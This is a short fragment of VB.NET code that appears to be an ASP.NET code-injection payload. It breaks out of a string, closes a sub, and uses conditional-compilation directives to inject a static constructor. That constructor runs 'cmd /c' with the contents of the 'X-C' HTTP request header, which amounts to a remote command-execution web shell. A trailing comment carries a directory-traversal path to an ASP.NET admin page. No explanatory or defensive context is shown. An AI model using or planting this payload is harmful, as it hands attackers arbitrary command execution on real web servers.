:",1)
#If P=0
End Sub
Shared Sub New
Dim s As New System.Diagnostics.ProcessStartInfo("cmd")
s.ArgumentList.Add("/c")
s.ArgumentList.Add(HttpContext.Current.Request.Headers("X-C"))
System.Diagnostics.Process.Start(s)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'572de030/.../.../.../.../.../.../.../.../Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles/default.aspx/sssssssssssssssssssss/..
